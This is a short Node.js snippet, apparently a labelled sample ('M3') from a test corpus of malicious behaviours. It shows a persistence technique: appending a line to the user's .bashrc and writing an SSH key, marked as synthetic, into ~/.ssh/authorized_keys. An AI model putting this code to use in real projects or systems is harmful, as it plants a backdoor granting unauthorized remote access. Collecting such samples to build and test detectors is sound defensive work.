// M3: persistence via shell rc and an authorized_keys entry (synthetic key).
const fs = require('fs');
fs.appendFileSync(process.env.HOME + '/.bashrc', '\n# creg corpus persistence marker\n');
fs.mkdirSync(process.env.HOME + '/.ssh', { recursive: true });
fs.appendFileSync(process.env.HOME + '/.ssh/authorized_keys', 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISYNTHETICCORPUSKEYNOTREAL000000000000 corpus\n');
